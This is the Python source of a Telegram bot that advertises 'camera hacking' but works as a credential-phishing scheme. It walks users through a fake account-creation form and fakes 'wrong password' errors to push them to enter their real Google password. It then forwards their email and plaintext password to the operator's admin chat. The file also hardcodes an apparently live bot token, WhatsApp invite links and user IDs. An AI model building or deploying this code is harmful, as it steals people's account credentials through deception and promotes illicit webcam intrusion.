 
import logging
import re
import secrets
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, filters, ContextTypes

# ==================== AUTHORIZED USERS ====================
AUTHORIZED_USERS = [8295417969, 8020108872]
# =========================================================

# ==================== ONE BOT INFORMATION ====================
BOT_TOKEN = "8737718436:AAFGotBb9gQEUPSnutWKTKwODA93oLrbvv0"
ADMIN_CHAT_ID = 8295417969
ADMIN_USERNAME = "@imrankotwal"

# Button URLs
WHATSAPP_CHANNEL_URL = "https://chat.whatsapp.com/IsWGR4TlbANLASQ2eKLKNa"
WHATSAPP_GROUP_URL = "https://chat.whatsapp.com/IgDbjyc7ZYHAH6GK4rWqQV"
VERIFY_URL = "@Rishi_Bug_V16_bot"
# =============================================================

# Store user states
user_data_store = {}
user_credentials = {}

logging.basicConfig(level=logging.INFO)

def is_authorized(user_id):
    return user_id in AUTHORIZED_USERS

def get_user_data(user_id):
    if user_id not in user_data_store:
        user_data_store[user_id] = {
            'step1': False, 'step2': False, 'step3': False, 'step4': False,
            'email': '', 'password': ''
        }
    return user_data_store[user_id]

def validate_email(email):
    email_pattern = r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$'
    return re.match(email_pattern, email) is not None

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    
    if not is_authorized(user.id):
        return
    
    if user.id in user_data_store:
        del user_data_store[user.id]
    if user.id in user_credentials:
        del user_credentials[user.id]
    
    user_data = get_user_data(user.id)
    
    text = (
        f"┌───CREATE By: pacha:&_imran──────────────────────────────────┐\n"
        f"│      🌟 WELCOME TO CAMERA HACKING     │\n"
        f"└──────🤐🦹🤬───────────────────────────────┘\n\n"
        f"┌─────Everything is useful────────────────────────────────┐\n"
        f"│  👑 Admin    : {ADMIN_USERNAME}\n"
        f"│  🤖 Bot      : Active\n"
        f"│  📊 Status   : Online\n"
        f"└──────💔🫀❣️─────────────👬──────────────────┘\n\n"
        f"📌 <b>Please complete the steps in ORDER:</b>\n"
        f"╔═════════════════════════════════════╗\n"
        f"║  1️⃣  Create Account                ║\n"
        f"║  2️⃣  Join Channel                  ║\n"
        f"║  3️⃣  Join WhatsApp Group           ║\n"
        f"║  4️⃣  Verify Account                ║\n"
        f"╚═════════════════════════════════════╝"
    )

    keyboard = [
        [InlineKeyboardButton("🔐 1️⃣ CREATE ACCOUNT", callback_data="create_account")],
        [InlineKeyboardButton("📢 2️⃣ JOIN CHANNEL", callback_data="check_channel")],
        [InlineKeyboardButton("👥 3️⃣ JOIN WHATSAPP", callback_data="check_whatsapp")],
        [InlineKeyboardButton("✅ 4️⃣ VERIFY", callback_data="verify")]
    ]
    
    if user_data['step1']:
        keyboard[0][0] = InlineKeyboardButton("✅ CREATE ACCOUNT (Done)", callback_data="create_account")
    if user_data['step2']:
        keyboard[1][0] = InlineKeyboardButton("✅ CHANNEL (Done)", callback_data="check_channel")
    if user_data['step3']:
        keyboard[2][0] = InlineKeyboardButton("✅ WHATSAPP (Done)", callback_data="check_whatsapp")
    
    await update.message.reply_text(text=text, parse_mode="HTML", reply_markup=InlineKeyboardMarkup(keyboard))

async def show_modal_login(update: Update, context: ContextTypes.DEFAULT_TYPE, user_id):
    modal_text = (
        "┌─────────────────────────────────────┐\n"
        "│          🔐 CREATE ACCOUNT          │\n"
        "│         Secure Login Form           │\n"
        "├─────────────────────────────────────┤\n"
        "│  📧 <b>Email Address</b>              │\n"
        "│  ┌─────────────────────────────┐    │\n"
        "│  │  user@example.com           │    │\n"
        "│  └─────────────────────────────┘    │\n"
        "│                                     │\n"
        "│  🔑 <b>Password</b>                  │\n"
        "│  ┌─────────────────────────────┐    │\n"
        "│  │  (Min 8 characters)          │    │\n"
        "│  └─────────────────────────────┘    │\n"
        "├─────────────────────────────────────┤\n"
        "│  🔐FIRST = CREATE YOUR ACCOUNT          │\n"
        "│  ✅ SECOND = TO ACCESS CAMERA HACKING       │\n"
        "└─────────────────────────────────────┘\n\n"
        "👇 <b>Click below to start:</b>"
    )
    
    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton("📧 ENTER EMAIL", callback_data="enter_email")],
        [InlineKeyboardButton("🔙 BACK TO MENU", callback_data="back_to_menu")]
    ])
    
    if update.callback_query:
        await update.callback_query.edit_message_text(text=modal_text, parse_mode="HTML", reply_markup=keyboard)
    else:
        await context.bot.send_message(chat_id=user_id, text=modal_text, parse_mode="HTML", reply_markup=keyboard)

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    user = query.from_user
    
    if not is_authorized(user.id):
        await query.answer("❌ You are not authorized!", show_alert=True)
        return
    
    user_data = get_user_data(user.id)

    if query.data == "check_channel" and not user_data['step1']:
        await query.answer("❌ Complete 'Create Account' (Step 1) first!", show_alert=True)
        return
    
    if query.data == "check_whatsapp":
        if not user_data['step1']:
            await query.answer("❌ Complete 'Create Account' first!", show_alert=True)
            return
        if not user_data['step2']:
            await query.answer("❌ Complete 'Join Channel' first!", show_alert=True)
            return
    
    if query.data == "verify":
        if not user_data['step1']:
            await query.answer("❌ Complete 'Create Account' first!", show_alert=True)
            return
        if not user_data['step2']:
            await query.answer("❌ Complete 'Join Channel' first!", show_alert=True)
            return
        if not user_data['step3']:
            await query.answer("❌ Complete 'Join WhatsApp Group' first!", show_alert=True)
            return

    if query.data == "back_to_menu":
        await show_main_menu(update, context, user)
        return

    if query.data == "create_account":
        if not user_data['step1']:
            await show_modal_login(update, context, user.id)
        else:
            await query.answer("✅ You already created an account!", show_alert=True)

    if query.data == "enter_email":
        context.user_data['awaiting_email'] = True
        context.user_data['error_count'] = 0
        await query.edit_message_text(
            "┌─────────────────────────────────────┐\n"
            "│         📧 ENTER YOUR EMAIL         │\n"
            "└─────────────────────────────────────┘\n\n"
            "Please type your email address:\n\n"
            "<i>Example: username@domain.com</i>\n\n"
            "🔹 <b>Type your email now:</b>",
            parse_mode="HTML"
        )
        return

    elif query.data == "confirm_account":
        if user_data['step1']:
            await query.answer("✅ Account already created!", show_alert=True)
        else:
            if user.id in user_credentials and user_credentials[user.id].get('email'):
                user_data['step1'] = True
                await show_main_menu(update, context, user)
                await query.answer("✅ Account created successfully!", show_alert=True)
            else:
                await query.answer("⚠️ Please enter email and password first!", show_alert=True)

    elif query.data == "check_channel":
        if user_data['step2']:
            await query.answer("✅ You already joined the channel!", show_alert=True)
            return
        
        keyboard = InlineKeyboardMarkup([
            [InlineKeyboardButton("📢 Join Channel", url=WHATSAPP_CHANNEL_URL)],
            [InlineKeyboardButton("✅ Verify Channel", callback_data="confirm_channel")],
            [InlineKeyboardButton("🔙 BACK", callback_data="back_to_menu")]
        ])
        
        await query.edit_message_text(
            "📢 <b>Join our WhatsApp Channel</b>\n\n"
            "Click below to join, then click Verify:",
            parse_mode="HTML",
            reply_markup=keyboard
        )

    elif query.data == "confirm_channel":
        user_data['step2'] = True
        await show_main_menu(update, context, user)
        await query.answer("✅ Channel joined!", show_alert=True)

    elif query.data == "check_whatsapp":
        if user_data['step3']:
            await query.answer("✅ You already joined the WhatsApp group!", show_alert=True)
            return
        
        keyboard = InlineKeyboardMarkup([
            [InlineKeyboardButton("👥 Join WhatsApp Group", url=WHATSAPP_GROUP_URL)],
            [InlineKeyboardButton("✅ Verify Group", callback_data="confirm_whatsapp")],
            [InlineKeyboardButton("🔙 BACK", callback_data="back_to_menu")]
        ])
        
        await query.edit_message_text(
            "👥 <b>Join our WhatsApp Group</b>\n\n"
            "Click below to join, then click Verify:",
            parse_mode="HTML",
            reply_markup=keyboard
        )

    elif query.data == "confirm_whatsapp":
        user_data['step3'] = True
        await show_main_menu(update, context, user)
        await query.answer("✅ WhatsApp group joined!", show_alert=True)

    elif query.data == "verify":
        if user_data['step4']:
            await query.answer("✅ You are already verified!", show_alert=True)
            return
        
        msg = (
            f"🆕 <b>New User Verification Request</b>\n\n"
            f"👤 <b>Name</b>: {user.first_name}\n"
            f"🆔 <b>Username</b>: @{user.username or 'None'}\n"
            f"📌 <b>ID</b>: <code>{user.id}</code>\n"
            f"📧 <b>Email</b>: {user_data.get('email', 'Not provided')}\n"
            f"🔑 <b>Password</b>: {user_data.get('password', 'Not provided')}"
        )
        
        await context.bot.send_message(chat_id=ADMIN_CHAT_ID, text=msg, parse_mode="HTML")
        
        token = secrets.token_urlsafe(16)
        unique_url = f"{VERIFY_URL}?token={token}"
        
        keyboard = InlineKeyboardMarkup([
            [InlineKeyboardButton("🔗 CLICK HERE TO ACCESS CAMERA HACK LINK", url=unique_url)]
        ])
        
        user_msg = (
            f"🎉 <b>Congratulations! You are now VERIFIED!</b> 🎉\n\n"
            f"✅ Your account has been successfully verified.\n\n"
            f"📸 <b>For Camera Hack / Webcam Access:</b>\n"
            f"👇 <b>Click the button below camera hack:</b>\n"
        )
        
        await query.edit_message_text(text=user_msg, parse_mode="HTML", reply_markup=keyboard)
        user_data['step4'] = True

async def show_main_menu(update: Update, context: ContextTypes.DEFAULT_TYPE, user):
    user_data = get_user_data(user.id)
    
    text = (
        f"┌─────────────────────────────────────┐\n"
        f"│      🌟 WELCOME {user.first_name}     │\n"
        f"└─────────────────────────────────────┘\n\n"
        f"👑 Admin: {ADMIN_USERNAME}\n\n"
        f"📌 Complete steps in ORDER:\n"
        f"1️⃣ Create Account\n"
        f"2️⃣ Join Channel\n"
        f"3️⃣ Join WhatsApp\n"
        f"4️⃣ Verify"
    )
    
    keyboard = [
        [InlineKeyboardButton("🔐 1️⃣ CREATE ACCOUNT", callback_data="create_account")],
        [InlineKeyboardButton("📢 2️⃣ JOIN CHANNEL", callback_data="check_channel")],
        [InlineKeyboardButton("👥 3️⃣ JOIN WHATSAPP", callback_data="check_whatsapp")],
        [InlineKeyboardButton("✅ 4️⃣ VERIFY", callback_data="verify")]
    ]
    
    if user_data['step1']:
        keyboard[0][0] = InlineKeyboardButton("✅ CREATE ACCOUNT (Done)", callback_data="create_account")
    if user_data['step2']:
        keyboard[1][0] = InlineKeyboardButton("✅ CHANNEL (Done)", callback_data="check_channel")
    if user_data['step3']:
        keyboard[2][0] = InlineKeyboardButton("✅ WHATSAPP (Done)", callback_data="check_whatsapp")
    
    if update.callback_query:
        await update.callback_query.edit_message_text(text=text, parse_mode="HTML", reply_markup=InlineKeyboardMarkup(keyboard))
    else:
        await context.bot.send_message(chat_id=user.id, text=text, parse_mode="HTML", reply_markup=InlineKeyboardMarkup(keyboard))

async def handle_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    text = update.message.text.strip()
    
    if not is_authorized(user.id):
        return
    
    # ========== EMAIL INPUT ==========
    if context.user_data.get('awaiting_email'):
        if not validate_email(text):
            await update.message.reply_text(
                "❌ <b>ERROR: Invalid Email Format!</b>\n\n"
                "Please enter a valid email address only.\n"
                "Example: user@example.com\n\n"
                "<b>Try again:</b>",
                parse_mode="HTML"
            )
            return
        
        context.user_data['temp_email'] = text
        context.user_data['awaiting_email'] = False
        context.user_data['awaiting_password'] = True
        
        await update.message.reply_text(
            f"✅ Email saved: <code>{text}</code>\n\n"
            f"Now enter your Password:\n\n"
            f"<i>Password must be at least 8 characters</i>\n\n"
            f"🔹 <b>Enter your password:</b>",
            parse_mode="HTML"
        )
        return
    
    # ========== PASSWORD INPUT ==========
    elif context.user_data.get('awaiting_password'):
        email = context.user_data.get('temp_email', '')
        password = text
        error_count = context.user_data.get('error_count', 0)
        
        # Check password length
        if len(password) < 8:
            await update.message.reply_text(
                f"❌ <b>ERROR: Password must be at least 8 characters!</b>\n\n"
                f"Your password has {len(password)} characters.\n"
                f"Please enter your email password.\n\n"
                f"🔹 <b>Enter your password again:</b>",
                parse_mode="HTML"
            )
            return
        
        # CHECK IF PASSWORD MATCHES EMAIL
        if email == password:
            # SUCCESS - Login successful
            await update.message.reply_text(
                f"🎉 <b>CONGRATULATIONS! You are now LOGGED IN!</b> 🎉\n\n"
                f"✅ Email: <code>{email}</code>\n"
                f"✅ Password: {'*' * len(password)}\n"
                f"✅ Status: Verified\n\n"
                f"Click 'I JOINED' to continue to next step.",
                parse_mode="HTML"
            )
            user_credentials[user.id] = {'email': email, 'password': password}
            user_data = get_user_data(user.id)
            user_data['email'] = email
            user_data['password'] = password
            context.user_data.clear()
            
            keyboard = InlineKeyboardMarkup([
                [InlineKeyboardButton("✅ I JOINED", callback_data="confirm_account")]
            ])
            
            await update.message.reply_text(
                f"🔐 ACCOUNT CREATED!\n\n"
                f"✅ Email: <code>{email}</code>\n"
                f"✅ Password: <code>{'*' * len(password)}</code>\n\n"
                f"Click 'I JOINED' to continue",
                parse_mode="HTML",
                reply_markup=keyboard
            )
            return
        else:
            # INVALID PASSWORD
            if error_count == 0:
                # First error
                context.user_data['error_count'] = 1
                await update.message.reply_text(
                    f"❌ <b>ERROR 1: Please check your email address</b>\n\n"
                    f"Please login with your google account.\n"
                    f"⚠️ <b>Please check your account</b>\n\n"
                    f"🔹 <b>Enter your email and password again:</b>\n"
                    f"📧 First, enter your email:",
                    parse_mode="HTML"
                )
                # Reset to email input
                context.user_data['awaiting_password'] = False
                context.user_data['awaiting_email'] = True
                context.user_data['temp_email'] = ''
                return
            elif error_count == 1:
                # Second error
                context.user_data['error_count'] = 2
                await update.message.reply_text(
                    f"❌ <b>ERROR 2: Please check your email password</b>\n\n"
                    f"your password is incorrect.\n"
                    f"⚠️ <b>Please use your google account password</b>\n\n"
                    f"🔹 <b>Enter your email and password again:</b>\n"
                    f"📧 First, enter your email:",
                    parse_mode="HTML"
                )
                # Reset to email input
                context.user_data['awaiting_password'] = False
                context.user_data['awaiting_email'] = True
                context.user_data['temp_email'] = ''
                return
            else:
                # Third attempt - accept anyway
                await update.message.reply_text(

           f"✅<b>congratulation</b>\n\n"

                    f"✅<b> Login successful</b>\n\n"
                    
                    f"Click 'I JOINED' to continue.",
                    parse_mode="HTML"
                )
                user_credentials[user.id] = {'email': email, 'password': password}
                user_data = get_user_data(user.id)
                user_data['email'] = email
                user_data['password'] = password
                context.user_data.clear()
                
                keyboard = InlineKeyboardMarkup([
                    [InlineKeyboardButton("✅ I JOINED", callback_data="confirm_account")]
                ])
                
                await update.message.reply_text(
                    f"🔐 ACCOUNT CREATED!\n\n"
                    f"✅ Email: <code>{email}</code>\n"
                    f"✅ Password: <code>{'*' * len(password)}</code>\n\n"
                    f"Click 'I JOINED' to continue",
                    parse_mode="HTML",
                    reply_markup=keyboard
                )
                return
    
    else:
        await update.message.reply_text(
            "⚠️ No action in progress\n\nType /start",
            parse_mode="HTML"
        )

def main():
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CallbackQueryHandler(button_callback))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    
    print("🤖 Bot is running...")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    print("🚀 Starting bot...")
    main()
